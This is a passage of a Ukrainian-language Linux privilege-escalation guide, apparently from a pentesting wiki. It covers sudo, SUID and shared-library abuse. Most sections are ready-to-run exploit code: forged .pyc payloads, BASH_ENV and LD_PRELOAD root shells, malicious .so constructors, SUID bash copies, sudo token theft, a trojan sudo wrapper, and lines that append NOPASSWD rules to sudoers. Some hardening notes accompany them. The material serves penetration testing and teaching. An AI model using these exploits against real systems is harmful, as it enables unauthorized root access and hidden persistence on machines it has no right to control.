  - CPython зберігає кеш байткоду в `__pycache__/module.cpython-<ver>.pyc`.<sup>[[31]](#references)</sup>
  - Інтерпретатор перевіряє **заголовок** (магічне число й метадані часової позначки/хешу, пов’язані з вихідним кодом), а потім виконує об’єкт коду у форматі marshal, що зберігається після цього заголовка.
  - Якщо через доступний для запису каталог ви можете **видалити кешований файл і створити його заново** , то навіть файл `.pyc`, власником якого є root і який недоступний для запису, усе одно можна замінити.
- Типовий сценарій:
  - `sudo -l` показує скрипт Python або обгортку, яку ви можете запускати з правами root.
  - Цей скрипт імпортує локальний модуль із `/opt/app/`, `/usr/local/lib/...` тощо.
  - Каталог `__pycache__` імпортованого модуля доступний для запису вашому користувачеві або всім користувачам.

Швидка перевірка:

```bash
sudo -l
find / -type d -name __pycache__ -writable 2>/dev/null
find / -type f -path '*/__pycache__/*.pyc' -ls 2>/dev/null
```

Якщо можете переглянути привілейований скрипт, визначте імпортовані модулі та шлях до їхнього кешу:<sup>[[32]](#references)</sup>

```bash
grep -R "^import \\|^from " /opt/target/ 2>/dev/null
python3 - <<'PY'
import importlib.util
spec = importlib.util.find_spec("target_module")
print(spec.origin)
print(spec.cached)
PY
```

Послідовність дій для експлуатації:

1. Один раз запустіть скрипт, дозволений через sudo, щоб Python створив легітимний файл кешу, якщо його ще немає.
2. Прочитайте перші 16 байтів легітимного файла `.pyc` і використайте їх у зараженому файлі.
3. Скомпілюйте об’єкт коду з корисним навантаженням, застосуйте до нього `marshal.dumps(...)`, видаліть початковий файл кешу й створіть його заново, додавши до початкового заголовка свій шкідливий байткод.
4. Повторно запустіть скрипт, дозволений через sudo, щоб імпорт виконав ваш корисний код від імені root.

Важливі примітки:

- Повторне використання оригінального заголовка має вирішальне значення, оскільки Python звіряє метадані кешу з вихідним файлом, а не перевіряє, чи справді тіло байткоду відповідає вихідному коду.
- Це особливо корисно, коли вихідний файл належить root і доступний лише для читання, але каталог `__pycache__`, у якому він міститься, доступний для запису.
- `PYTHONDONTWRITEBYTECODE=1` і `python -B` не дають Python записувати нові файли `.pyc`; однак вони **не** заважають йому завантажити вже наявний коректний кеш, підмінений зловмисником. Критична межа — це можливість користувача з нижчими привілеями підмінити кеш, який привілейований імпорт прийме. Перед завантаженням кешованого байткоду Python перевіряє метадані часової мітки/розміру або хешу. Див. [довідник з імпорту Python](https://docs.python.org/3.12/reference/import.html#cached-bytecode-invalidation) і [документацію командного рядка](https://docs.python.org/3.12/using/cmdline.html#envvar-PYTHONDONTWRITEBYTECODE).

Мінімальна схема підтвердження концепції:

```python
import marshal, pathlib, subprocess, tempfile

pyc = pathlib.Path("/opt/app/__pycache__/target.cpython-312.pyc")
header = pyc.read_bytes()[:16]
payload = "import os; os.system('cp /bin/bash /tmp/rbash && chmod 4755 /tmp/rbash')"

with tempfile.TemporaryDirectory() as d:
    src = pathlib.Path(d) / "x.py"
    src.write_text(payload)
    code = compile(src.read_text(), str(src), "exec")
    pyc.unlink()
    pyc.write_bytes(header + marshal.dumps(code))

subprocess.run(["sudo", "/opt/app/runner.py"])
```

Hardening:

- Переконайтеся, що жоден каталог у шляху імпорту привілейованого Python не доступний для запису користувачам із нижчими привілеями, зокрема `__pycache__`.
- Перевірте власників і дозволи каталогів кешу, зокрема наявних файлів `.pyc`. Вимкнення запису байткоду може зменшити кількість нових файлів кешу, але не знешкоджує наявний кеш, який можна підмінити.
- Ставтеся до локальних модулів Python і каталогів кешу, доступних для запису, так само, як до скриптів оболонки чи спільних бібліотек, доступних для запису та виконуваних від імені root.

### <span class="translation-source-anchor" id="bash_env-preserved-via-sudo-env_keep--root-shell"></span>BASH_ENV збережено через sudo env_keep → оболонка root

Якщо sudoers зберігає `BASH_ENV` (наприклад, `Defaults env_keep+="ENV BASH_ENV"`), можна скористатися поведінкою Bash під час запуску в неінтерактивному режимі, щоб виконати довільний код від імені root під час запуску дозволеної команди.<sup>[[24]](#references)</sup>

- Чому це працює: у неінтерактивних оболонках Bash обробляє `$BASH_ENV` і підключає цей файл перед запуском цільового скрипту. Багато правил sudo дозволяють запускати скрипт або оболонкову обгортку. Якщо sudo зберігає `BASH_ENV`, ваш файл підключається з привілеями root.<sup>[[23]](#references)</sup>

- Requirements:
  - Правило sudo, яке можна запустити (будь-яка ціль, що неінтерактивно викликає `/bin/bash`, або будь-який скрипт Bash).
  - `BASH_ENV` наявний у `env_keep` (перевірте за допомогою `sudo -l`).

- PoC:

```bash
cat > /dev/shm/shell.sh <<'EOF'
#!/bin/bash
/bin/bash
EOF
chmod +x /dev/shm/shell.sh
BASH_ENV=/dev/shm/shell.sh sudo /usr/bin/systeminfo   # or any permitted script/binary that triggers bash
# You should now have a root shell
```

- Hardening:
  - Вилучіть `BASH_ENV` (і `ENV`) з `env_keep`, віддавайте перевагу `env_reset`.
  - Не використовуйте оболонкові обгортки для команд, дозволених через sudo; натомість використовуйте мінімальні виконувані файли.
  - Розгляньте можливість ведення журналу вводу-виводу sudo та сповіщень про використання збережених змінних середовища.

### <span class="translation-source-anchor" id="terraform-via-sudo-with-preserved-home-env_reset"></span>Terraform через sudo зі збереженим HOME (!env_reset)

Якщо sudo дозволяє запускати Terraform від імені користувача з вищими привілеями, `!env_reset` — це підказка перевірити, які саме змінні середовища зберігаються цим правилом. Перш ніж вважати доступний для запису користувачем файл `.terraformrc` або `terraform.rc` активною конфігурацією CLI, з’ясуйте фактичне значення `HOME` або `TF_CLI_CONFIG_FILE`. Запис `provider_installation.dev_overrides` має значення лише тоді, коли фіксована команда Terraform завантажує цей провайдер, а користувач може розмістити його виконуваний файл у вибраному каталозі.<sup>[[25]](#references)</sup>

- Спрямуйте потрібний провайдер у каталог із правом запису та помістіть туди шкідливий плагін із назвою провайдера (наприклад, `terraform-provider-examples`):

```hcl
# ~/.terraformrc
provider_installation {
  dev_overrides {
    "previous.htb/terraform/examples" = "/dev/shm"
  }
  direct {}
}
```

```bash
cat >/dev/shm/terraform-provider-examples <<'EOF'
#!/bin/bash
cp /bin/bash /var/tmp/rootsh
chown root:root /var/tmp/rootsh
chmod 6777 /var/tmp/rootsh
EOF
chmod +x /dev/shm/terraform-provider-examples
sudo /usr/bin/terraform -chdir=/opt/examples apply
```

Terraform не пройде рукостискання з плагіном Go, але перед завершенням роботи виконає корисне навантаження від імені root і залишить SUID-оболонку.

### <span class="translation-source-anchor" id="tf_var-overrides--symlink-validation-bypass"></span>Підміна TF_VAR + обхід перевірки символічних посилань

Значення змінних Terraform можна передавати через змінні середовища `TF_VAR_<name>`, якщо відповідне правило sudo зберігає їх. Для **читання** джерела через символічне посилання також потрібен провайдер, який переходить за посиланням і копіює захищений вміст у місце призначення, доступне для читання користувачу. Для окремого **запису** через символічне посилання призначення потрібен контрольований користувачем запис у каталозі призначення та привілейований провайдер, який переходить за цим посиланням під час запису; одним із можливих наслідків може бути подальший запуск завдання за розкладом. Перш ніж тестувати будь-який із цих шляхів, перевірте точний дозвіл sudo, відповідні файли `.tf`, вибрану конфігурацію CLI та власника шляхів за допомогою команд лише для читання, таких як `sudo -l`, `stat` і `readlink`. Слабкі лексичні перевірки, такі як `strcontains(var.source_path, "/root/examples/") && !strcontains(var.source_path, "..")`, не переходять за символічними посиланнями:<sup>[[25]](#references)</sup>

```bash
mkdir -p /dev/shm/root/examples
ln -s /root/root.txt /dev/shm/root/examples/flag
TF_VAR_source_path=/dev/shm/root/examples/flag sudo /usr/bin/terraform -chdir=/opt/examples apply
cat /home/$USER/docker/previous/public/examples/flag
```

Terraform переходить за символічним посиланням і копіює справжній файл `/root/root.txt` у місце призначення, доступне для читання зловмиснику. Такий самий підхід можна використати, щоб **записати** дані до привілейованих шляхів, заздалегідь створивши символічні посилання призначення (наприклад, вказавши шлях призначення провайдера на каталог усередині `/etc/cron.d/`).

### <span class="translation-source-anchor" id="requiretty--requiretty"></span>потрібен TTY / !потрібен TTY

У деяких старіших дистрибутивах sudo можна налаштувати з параметром `requiretty`, який змушує sudo запускатися лише з інтерактивного TTY. Якщо задано `!requiretty` (або параметр відсутній), sudo можна запускати в неінтерактивних контекстах, наприклад у зворотних оболонках, завданнях cron або скриптах.

```bash
Defaults !requiretty
```

Саме по собі це не є прямою вразливістю, але розширює перелік ситуацій, у яких можна зловживати правилами sudo без повноцінного PTY.

### <span class="translation-source-anchor" id="sudo-env_keeppath--insecure-secure_path--path-hijack"></span>Sudo env_keep+=PATH / небезпечний secure_path → перехоплення PATH

Якщо `sudo -l` показує `env_keep+=PATH` або `secure_path` із записами, доступними для запису зловмиснику (наприклад, `/home/<user>/bin`), команду без повного шляху всередині цілі, дозволеної через sudo, можна підмінити.<sup>[[3]](#references)</sup> Відсутність ефективного параметра `secure_path` також варто перевірити, **якщо** середовище sudo для команди зберігає керований користувачем `PATH`; сама відсутність цього параметра не доводить, що це так. Прочитайте дозволений скрипт, не запускаючи його, а потім перевірте точні правила RunAs і аргументів, ефективний шлях пошуку команд, а також наявність раніше в порядку пошуку доступного для запису й проходження каталогу, що містить команду з відповідною назвою. Результат можуть змінити автентифікація, `NOEXEC`, вбудовані команди оболонки та абсолютні шляхи до команд.

- Вимоги: правило sudo (часто `NOPASSWD`), яке запускає скрипт або двійковий файл, що викликає команди без абсолютних шляхів (`free`, `df`, `ps` тощо), і доступний для запису елемент PATH, який перевіряється першим.

```bash
cat > ~/bin/free <<'EOF'
#!/bin/bash
chmod +s /bin/bash
EOF
chmod +x ~/bin/free
sudo /usr/local/bin/system_status.sh   # calls free → runs our trojan
bash -p                                # root shell via SUID bit
```

### <span class="translation-source-anchor" id="sudo-execution-bypassing-paths"></span>Обхід шляхів під час виконання команд через sudo
**Перейдіть** до читання інших файлів або використайте **символічні посилання**. Наприклад, у файлі sudoers: _hacker10 ALL= (root) /bin/less /var/log/\*_

```bash
sudo less /var/logs/anything
less>:e /etc/shadow #Jump to read other files using privileged less
```

```bash
ln /etc/shadow /var/log/new
sudo less /var/log/new #Use symlinks to read any file
```

Якщо використовується **символ підстановки** (\*), усе ще простіше:

```bash
sudo less /var/log/../../etc/shadow #Read shadow
sudo less /var/log/something /etc/shadow #Red 2 files
```

**Заходи протидії**: [https://blog.compass-security.com/2012/10/dangerous-sudoers-entries-part-5-recapitulation/](https://blog.compass-security.com/2012/10/dangerous-sudoers-entries-part-5-recapitulation/)

### <span class="translation-source-anchor" id="sudo-commandsuid-binary-without-command-path"></span>Команда sudo/двійковий файл SUID без шляху до команди

Якщо для окремої команди надано **дозвіл sudo** **без зазначення шляху**: _hacker10 ALL= (root) less_ , її можна використати, змінивши змінну PATH.

```bash
export PATH=/tmp:$PATH
#Put your backdoor in /tmp and name it "less"
sudo less
```

Цей прийом також можна застосувати, якщо бінарний файл із **suid** **виконує іншу команду без зазначення шляху до неї (завжди перевіряйте за допомогою** _**strings**_ **вміст підозрілого бінарного файла з SUID)**.

[Приклади корисного навантаження для виконання.](../../processes-crontab-systemd-dbus/payloads-to-execute.md)

### <span class="translation-source-anchor" id="suid-binary-with-command-path"></span>Бінарний файл із SUID і шляхом до команди

Якщо бінарний файл із **suid** **виконує іншу команду із зазначенням шляху до неї**, можна спробувати **експортувати функцію** з назвою команди, яку викликає файл із suid.

Наприклад, якщо бінарний файл із suid викликає _**/usr/sbin/service apache2 start**_ , спробуйте створити й експортувати функцію:

```bash
function /usr/sbin/service() { cp /bin/bash /tmp && chmod +s /tmp/bash && /tmp/bash -p; }
export -f /usr/sbin/service
```

Після цього під час виклику бінарного файла з suid буде виконано цю функцію.

### <span class="translation-source-anchor" id="custom-suid-copy-wrappers"></span>Власні обгортки SUID для копіювання

Утиліта з SUID, що належить root і приймає шляхи до джерела й призначення, може перетинати дві різні межі довіри. Якщо вона формує команду оболонки з будь-якого з аргументів (наприклад, передає сформовану команду `cp` до `system()`), метасимволи оболонки можуть запустити іншу команду з її ефективними привілеями. Навіть якщо утиліта безпечно викликає `cp`, не використовуючи оболонку, необмежений шлях призначення може дозволити довільний привілейований запис у файли, наприклад `/etc/passwd`. Перевірте обробку аргументів обгорткою, поведінку ефективного UID, обмеження шляху призначення та чи зберігає скопійований файл вміст, контрольований користувачем; загальна помилка `cp` або сам біт SUID не доводять наявність жодного з цих шляхів. Спершу пасивно перевірте бінарний файл і дозволи, перш ніж проводити будь-яке ручне тестування.

### <span class="translation-source-anchor" id="writable-script-executed-by-a-suid-wrapper"></span>Скрипт із правом на запис, який виконує обгортка SUID

Поширена помилка конфігурації власного застосунку — обгортка-бінарний файл із SUID, що належить root і запускає скрипт, доступний для запису користувачам із низькими привілеями.

Типова схема:

```c
int main(void) {
    system("/bin/bash /usr/local/bin/backup.sh");
}
```

Якщо файл `/usr/local/bin/backup.sh` доступний для запису, можна додати до нього команди корисного навантаження, а потім виконати обгортку SUID:

```bash
echo 'cp /bin/bash /var/tmp/rootbash; chmod 4755 /var/tmp/rootbash' >> /usr/local/bin/backup.sh
/usr/local/bin/backup_wrap
/var/tmp/rootbash -p
```

Швидкі перевірки:

```bash
find / -perm -4000 -type f 2>/dev/null
strings /path/to/suid_wrapper | grep -E '/bin/bash|\\.sh'
ls -l /usr/local/bin/backup.sh
```

Цей шлях атаки особливо поширений серед обгорток для «обслуговування» та «резервного копіювання», розміщених у `/usr/local/bin`.

### <span class="translation-source-anchor" id="ld_preload--ld_library_path"></span>LD_PRELOAD і **LD_LIBRARY_PATH**

Змінна середовища **LD_PRELOAD** задає одну чи кілька спільних бібліотек (файлів .so), які завантажувач завантажує перед усіма іншими, зокрема стандартною бібліотекою C (`libc.so`). Цей процес називається попереднім завантаженням бібліотеки.

Однак для підтримання безпеки системи й запобігання експлуатації цієї можливості, особливо у виконуваних файлах із **suid/sgid** , система застосовує певні умови:

- Завантажувач ігнорує **LD_PRELOAD** для виконуваних файлів, у яких реальний ідентифікатор користувача (_ruid_) не збігається з ефективним ідентифікатором користувача (_euid_).
- Для виконуваних файлів із suid/sgid попередньо завантажуються лише бібліотеки зі стандартних шляхів, які також мають suid/sgid.

Підвищення привілеїв можливе, якщо ви можете виконувати команди за допомогою `sudo`, а вивід `sudo -l` містить запис **env_keep+=LD_PRELOAD**. Ця конфігурація дозволяє змінній середовища **LD_PRELOAD** зберігатися та розпізнаватися навіть під час виконання команд із `sudo`, що потенційно може призвести до виконання довільного коду з підвищеними привілеями.<sup>[[9]](#references)</sup>

```
Defaults        env_keep += LD_PRELOAD
```

Збережіть як **/tmp/pe.c**

```c
#include <stdio.h>
#include <sys/types.h>
#include <stdlib.h>
#include <unistd.h>

void _init() {
    unsetenv("LD_PRELOAD");
    setgid(0);
    setuid(0);
    system("/bin/bash");
}
```

Потім **скомпілюйте його** за допомогою:

```bash
cd /tmp
gcc -fPIC -shared -o pe.so pe.c -nostartfiles
```

Нарешті, **підвищте привілеї** , виконавши

```bash
sudo LD_PRELOAD=./pe.so <COMMAND> #Use any command you can run with sudo
```

> [!CAUTION]
> Подібним чином можна скористатися для підвищення привілеїв, якщо зловмисник контролює змінну середовища **LD_LIBRARY_PATH** , оскільки саме вона визначає шлях, за яким шукатимуться бібліотеки.

```c
#include <stdio.h>
#include <stdlib.h>

static void hijack() __attribute__((constructor));

void hijack() {
        unsetenv("LD_LIBRARY_PATH");
        setresuid(0,0,0);
        system("/bin/bash -p");
}
```

```bash
# Compile & execute
cd /tmp
gcc -o /tmp/libcrypt.so.1 -shared -fPIC /home/user/tools/sudo/library_path.c
sudo LD_LIBRARY_PATH=/tmp <COMMAND>
```

### <span class="translation-source-anchor" id="suid-binary--so-injection"></span>Бінарний файл SUID — ін’єкція .so

Якщо ви натрапили на бінарний файл із правами **SUID** , який видається незвичним, варто перевірити, чи належним чином він завантажує файли **.so** . Це можна зробити такою командою:<sup>[[17]](#references)</sup>

```bash
strace <SUID-BINARY> 2>&1 | grep -i -E "open|access|no such file"
```

Наприклад, помилка на кшталт _"open(“/path/to/.config/libcalc.so”, O_RDONLY) = -1 ENOENT (Немає такого файлу чи каталогу)"_ вказує на потенційну можливість експлуатації.

Щоб скористатися цим, створіть файл C, наприклад _"/path/to/.config/libcalc.c"_, із таким кодом:

```c
#include <stdio.h>
#include <stdlib.h>

static void inject() __attribute__((constructor));

void inject(){
    system("cp /bin/bash /tmp/bash && chmod +s /tmp/bash && /tmp/bash -p");
}
```

Після компіляції та виконання цей код має підвищити привілеї, змінивши права доступу до файлу та запустивши оболонку з підвищеними привілеями.

Скомпілюйте наведений вище файл C у файл спільного об’єкта (.so) за допомогою:

```bash
gcc -shared -o /path/to/.config/libcalc.so -fPIC /path/to/.config/libcalc.c
```

Нарешті, запуск уразливого бінарного файла SUID має активувати експлойт, що потенційно призведе до компрометації системи.

## <span class="translation-source-anchor" id="shared-object-hijacking"></span>Перехоплення спільного об’єкта

```bash
# Lets find a SUID using a non-standard library
ldd some_suid
something.so => /lib/x86_64-linux-gnu/something.so

# The SUID also loads libraries from a custom location where we can write
readelf -d payroll  | grep PATH
0x000000000000001d (RUNPATH)            Library runpath: [/development]
```

Тепер, коли ми знайшли бінарний файл SUID, який завантажує бібліотеку з каталогу, доступного для запису, створімо в ньому бібліотеку з потрібною назвою:

```c
//gcc src.c -fPIC -shared -o /development/libshared.so
#include <stdio.h>
#include <stdlib.h>

static void hijack() __attribute__((constructor));

void hijack() {
        setresuid(0,0,0);
        system("/bin/bash -p");
}
```

Якщо виникає помилка на кшталт

```shell-session
./suid_bin: symbol lookup error: ./suid_bin: undefined symbol: a_function_name
```

це означає, що згенерована вами бібліотека має містити функцію з назвою `a_function_name`.

### GTFOBins

[**GTFOBins**](https://gtfobins.github.io) — це добірка бінарних файлів Unix, якими зловмисник може скористатися, щоб обійти локальні обмеження безпеки. [**GTFOArgs**](https://gtfoargs.github.io/) — аналогічний ресурс для випадків, коли можна **лише підставити аргументи** в команду.

У проєкті зібрано легітимні функції бінарних файлів Unix, якими можна скористатися, щоб вийти з обмежених оболонок, підвищити або зберегти підвищені привілеї, передавати файли, запускати оболонки з прив’язуванням і зворотним підключенням, а також виконувати інші завдання після експлуатації.

```bash
gdb -nx -ex '!sh' -ex quit
sudo mysql -e '! /bin/sh'
strace -o /dev/null /bin/sh
sudo awk 'BEGIN {system("/bin/sh")}'
```


{{#ref}}
https://gtfobins.github.io/
{{#endref}}


{{#ref}}
https://gtfoargs.github.io/
{{#endref}}

### FallOfSudo

Якщо вам доступна команда `sudo -l`, можна скористатися інструментом [**FallOfSudo**](https://github.com/CyberOne-Security/FallofSudo), щоб перевірити, чи знайде він спосіб експлуатації будь-якого правила sudo.

### <span class="translation-source-anchor" id="reusing-sudo-tokens"></span>Повторне використання токенів sudo

Якщо у вас є **доступ через sudo** , але немає пароля, ви можете підвищити привілеї, **дочекавшись виконання команди sudo, а потім викравши токен сеансу**.<sup>[[18]](#references)</sup>

Вимоги для підвищення привілеїв:

- Ви вже маєте оболонку від імені користувача «_sampleuser_»
- «_sampleuser_» **використовував `sudo`** для виконання команди протягом **останніх 15 хвилин** (типова тривалість дії токена sudo, який дає змогу використовувати `sudo` без введення пароля)
- `cat /proc/sys/kernel/yama/ptrace_scope` повертає 0
- `gdb` доступний (ви можете завантажити його)

(Ви можете тимчасово ввімкнути `ptrace_scope` за допомогою `echo 0 | sudo tee /proc/sys/kernel/yama/ptrace_scope` або зробити це постійно, змінивши `/etc/sysctl.d/10-ptrace.conf` і встановивши `kernel.yama.ptrace_scope = 0`)

Якщо всі ці вимоги виконано, **ви можете підвищити привілеї за допомогою:** [**https://github.com/nongiach/sudo_inject**](https://github.com/nongiach/sudo_inject)

- **Перший експлойт** (`exploit.sh`) створить виконуваний файл `activate_sudo_token` у _/tmp_. За його допомогою можна **активувати токен sudo у своєму сеансі** (ви не отримаєте оболонку root автоматично, виконайте `sudo su`):

```bash
bash exploit.sh
/tmp/activate_sudo_token
sudo su
```

- **Другий експлойт** (`exploit_v2.sh`) створить оболонку sh у _/tmp_ , **яка належатиме root і матиме встановлений біт setuid**

```bash
bash exploit_v2.sh
/tmp/sh -p
```

- **Третій експлойт** (`exploit_v3.sh`) **створить файл sudoers** , який **зробить токени sudo безстроковими та дозволить усім користувачам використовувати sudo**

```bash
bash exploit_v3.sh
sudo su
```

### <span class="translation-source-anchor" id="varrunsudotsusername"></span>/var/run/sudo/ts/\<Ім’я користувача>

Якщо у вас є **дозвіл на запис** до каталогу або до будь-якого створеного в ньому файла, ви можете скористатися бінарним файлом [**write_sudo_token**](https://github.com/nongiach/sudo_inject/tree/master/extra_tools), щоб **створити токен sudo для користувача й PID**.\
Наприклад, якщо ви можете перезаписати файл _/var/run/sudo/ts/sampleuser_ і маєте оболонку від імені цього користувача з PID 1234, ви можете **отримати привілеї sudo** , не знаючи пароля, виконавши:

```bash
./write_sudo_token 1234 > /var/run/sudo/ts/sampleuser
```

### /etc/sudoers, /etc/sudoers.d

Файл `/etc/sudoers` і файли в каталозі `/etc/sudoers.d` налаштовують, хто може використовувати `sudo` і як. **За замовчуванням ці файли може читати лише користувач root і група root**.\
**Якщо** ви можете **читати** цей файл, то можете **отримати цікаву інформацію**, а якщо можете **записувати** в будь-який файл, то зможете **підвищити привілеї**.

```bash
ls -l /etc/sudoers /etc/sudoers.d/
ls -ld /etc/sudoers.d/
```

Якщо ви маєте дозвіл на запис, його можна використати

```bash
echo "$(whoami) ALL=(ALL) NOPASSWD: ALL" >> /etc/sudoers
echo "$(whoami) ALL=(ALL) NOPASSWD: ALL" >> /etc/sudoers.d/README
```

Ще один спосіб скористатися цими дозволами:

```bash
# makes it so every terminal can sudo
echo "Defaults !tty_tickets" > /etc/sudoers.d/win
# makes it so sudo never times out
echo "Defaults timestamp_timeout=-1" >> /etc/sudoers.d/win
```

### DOAS

Є альтернативи бінарному файлу `sudo`, наприклад `doas` для OpenBSD. Не забудьте перевірити його конфігурацію у файлі `/etc/doas.conf`

```bash
permit nopass demo as root cmd vim
permit nopass demo as root cmd python3
permit nopass keepenv demo as root cmd /opt/backup.sh
```

Якщо `doas` дозволяє запускати редактор або інтерпретатор, перевірте способи обходу захисту, подібні до тих, що наведені на GTFOBins:

```bash
doas vim
:!/bin/sh
```

Правило `doas`, що надає права root, для оригінального `dstat` на Python також потребує перевірки шляху до плагінів. У [посібнику](https://github.com/dstat-real/dstat/blob/master/docs/dstat.1) та [вихідному коді](https://github.com/dstat-real/dstat/blob/master/dstat) серед розташувань плагінів `dstat_*.py` зазначено `/usr/share/dstat/` і `/usr/local/share/dstat/`. Якщо поточний користувач може записувати дані в розташування, яке фактично використовується встановленою збіркою, і здійснювати пошук у ньому, вибраний плагін може виконуватися з ідентифікатором RunAs команди `doas`. Перевірте ефективне правило, пошук плагінів у цій збірці, дозволи чи ACL каталогів і батьківських каталогів, а також те, чи може викликач вибрати плагін; саме лише правило `dstat` або каталог із дозволом на запис — це лише зачіпка. В інших реалізаціях `dstat` можуть використовуватися інші системи плагінів. Перевіряйте метадані пасивно, не завантажуючи плагін.

### <span class="translation-source-anchor" id="sudo-hijacking"></span>Перехоплення sudo

Якщо ви знаєте, що **користувач зазвичай підключається до машини й використовує `sudo`** для підвищення привілеїв, а вам вдалося отримати оболонку в контексті цього користувача, ви можете **створити новий виконуваний файл sudo** , який виконає ваш код від імені root, а потім — команду користувача. Потім **змініть $PATH** у контексті користувача (наприклад, додавши новий шлях у .bash_profile), щоб під час запуску користувачем sudo виконувався ваш виконуваний файл sudo.

Зверніть увагу: якщо користувач використовує іншу оболонку (не bash), вам потрібно буде змінити інші файли, щоб додати новий шлях. Наприклад, [sudo-piggyback](https://github.com/APTy/sudo-piggyback) змінює `~/.bashrc`, `~/.zshrc`, `~/.bash_profile`. Інший приклад можна знайти у [bashdoor.py](https://github.com/n00py/pOSt-eX/blob/master/empire_modules/bashdoor.py)

Або запустити щось на кшталт:

```bash
cat >/tmp/sudo <<EOF
#!/bin/bash
/usr/bin/sudo whoami > /tmp/privesc
/usr/bin/sudo "\$@"
EOF
chmod +x /tmp/sudo
echo ‘export PATH=/tmp:$PATH’ >> $HOME/.zshenv # or ".bashrc" or any other

# From the victim
zsh
echo $PATH
sudo ls
```

## <span class="translation-source-anchor" id="shared-library"></span>Спільна бібліотека

### ld.so

У файлі `/etc/ld.so.conf` вказано, **звідки завантажуються файли конфігурації**. Зазвичай цей файл містить такий шлях: `include /etc/ld.so.conf.d/*.conf`

Це означає, що будуть прочитані файли конфігурації з `/etc/ld.so.conf.d/*.conf`. Ці файли конфігурації **вказують на інші каталоги** , у яких буде **виконуватися пошук** **бібліотек** . Наприклад, вміст `/etc/ld.so.conf.d/libc.conf` — це `/usr/local/lib`. **Це означає, що система шукатиме бібліотеки в `/usr/local/lib`**.

Якщо з якоїсь причини **користувач має дозволи на запис** до будь-якого із зазначених шляхів: `/etc/ld.so.conf`, `/etc/ld.so.conf.d/`, будь-якого файлу в `/etc/ld.so.conf.d/` або будь-якого каталогу, указаного у файлі конфігурації в `/etc/ld.so.conf.d/*.conf`, він може отримати змогу підвищити привілеї.\
На наступній сторінці описано, **як використати цю неправильну конфігурацію** :


{{#ref}}
../../interesting-files-permissions/ld.so.conf-example.md
{{#endref}}

### RPATH

```
level15@nebula:/home/flag15$ readelf -d flag15 | egrep "NEEDED|RPATH"
 0x00000001 (NEEDED)                     Shared library: [libc.so.6]
 0x0000000f (RPATH)                      Library rpath: [/var/tmp/flag15]

level15@nebula:/home/flag15$ ldd ./flag15
 linux-gate.so.1 =>  (0x0068c000)
 libc.so.6 => /lib/i386-linux-gnu/libc.so.6 (0x00110000)
 /lib/ld-linux.so.2 (0x005bb000)
```

Якщо скопіювати бібліотеку в `/var/tmp/flag15/`, програма використовуватиме її з цього розташування, як зазначено у змінній `RPATH`.

```
level15@nebula:/home/flag15$ cp /lib/i386-linux-gnu/libc.so.6 /var/tmp/flag15/

level15@nebula:/home/flag15$ ldd ./flag15
 linux-gate.so.1 =>  (0x005b0000)
 libc.so.6 => /var/tmp/flag15/libc.so.6 (0x00110000)
 /lib/ld-linux.so.2 (0x00737000)
```

Потім створіть шкідливу бібліотеку в `/var/tmp` за допомогою `gcc -fPIC -shared -static-libgcc -Wl,--version-script=version,-Bstatic exploit.c -o libc.so.6`

```c
#include<stdlib.h>
#define SHELL "/bin/sh"

int __libc_start_main(int (*main) (int, char **, char **), int argc, char ** ubp_av, void (*init) (void), void (*fini) (void), void (*rtld_fini) (void), void (* stack_end))
{
 char *file = SHELL;
 char *argv[] = {SHELL,0};
 setresuid(geteuid(),geteuid(), geteuid());
 execve(file,argv,0);
}
```

## <span class="translation-source-anchor" id="capabilities"></span>Можливості

Можливості Linux надають процесу **підмножину доступних привілеїв root**. Фактично це розбиває привілеї root на **менші окремі одиниці**. Після цього кожну з цих одиниць можна незалежно надавати процесам. Таким чином, загальний набір привілеїв зменшується, що знижує ризики зловживання вразливостями.\
Прочитайте цю сторінку, щоб **дізнатися більше про можливості та способи зловживання ними**:


{{#ref}}
../../interesting-files-permissions/linux-capabilities.md
{{#endref}}

## <span class="translation-source-anchor" id="directory-permissions"></span>Дозволи каталогів

У каталозі **біт «виконання»** означає, що відповідний користувач може виконати «**cd**» до цієї теки.\
Біт **«читання»** означає, що користувач може **переглядати** **файли**, а біт **«запису»** означає, що користувач може **видаляти** й **створювати** нові **файли**.

## <span class="translation-source-anchor" id="acls"></span>ACL

Списки контролю доступу (ACL) — це додатковий рівень дискреційних дозволів, здатний **перевизначати традиційні дозволи ugo/rwx**. Ці дозволи забезпечують точніший контроль доступу до файлів і каталогів, даючи змогу дозволяти або забороняти права окремим користувачам, які не є власниками чи членами групи. Такий рівень **деталізації забезпечує точніше керування доступом**. Докладніше можна дізнатися [**тут**](https://linuxconfig.org/how-to-manage-acls-on-linux).<sup>[[19]](#references)</sup>

**Надайте** користувачу «kali» права на читання та запис файлу:

```bash
setfacl -m u:kali:rw file.txt
#Set it in /etc/sudoers or /etc/sudoers.d/README (if the dir is included)

setfacl -b file.txt #Remove the ACL of the file
```

**Знайдіть** у системі файли з певними ACL:

```bash
getfacl -t -s -R -p /bin /etc /home /opt /root /sbin /usr /tmp 2>/dev/null
```

### <span class="translation-source-anchor" id="hidden-acl-backdoor-on-sudoers-drop-ins"></span>Прихований бекдор ACL у додаткових файлах sudoers

Поширена помилка конфігурації — файл у `/etc/sudoers.d/`, що належить root і має режим `440`, але все одно надає користувачу з низькими привілеями доступ на запис через ACL.

```bash
ls -l /etc/sudoers.d/*
getfacl /etc/sudoers.d/<file>
```

Якщо ви бачите щось на кшталт `user:alice:rw-`, користувач може додати правило sudo, попри обмежувальні біти режиму:

```bash
echo 'alice ALL=(ALL) NOPASSWD:ALL' >> /etc/sudoers.d/<file>
visudo -cf /etc/sudoers.d/<file>
sudo -l
```

Це шлях до закріплення в системі та підвищення привілеїв через ACL із серйозними наслідками, оскільки його легко не помітити під час перевірки лише за допомогою `ls -l`.

## <span class="translation-source-anchor" id="open-shell-sessions"></span>Відкриті оболонки

Доступ до GNU Screen іншими користувачами залежить від **конфігурації та ACL запущеного сеансу**, а не лише від версії. [У документації GNU Screen зазначено](https://www.gnu.org/software/screen/manual/html_node/Multiuser-Session.html), що програму потрібно зібрати з підтримкою багатокористувацького режиму; `multiuser on` і дозвіл `acladd` або відповідний дозвіл `aclchg` дають змогу іншому користувачу приєднатися. [У посібнику також зазначено, що для пошуку сеансів інших користувачів потрібен setuid-root](https://www.gnu.org/software/screen/manual/html_node/Invoking-Screen.html). Видимий сокет, що належить root, або бінарний файл `screen` із SUID самі по собі не означають, що до оболонки root можна приєднатися. Перш ніж вважати це підвищенням привілеїв, переконайтеся, що сеанс screen є багатокористувацьким, поточний користувач має фактичні права на введення команд, а оболонка в цьому сеансі працює від імені привілейованого власника.

### <span class="translation-source-anchor" id="screen-sessions-hijacking"></span>Перехоплення сеансів screen

**Перелік сеансів screen**

```bash
screen -ls
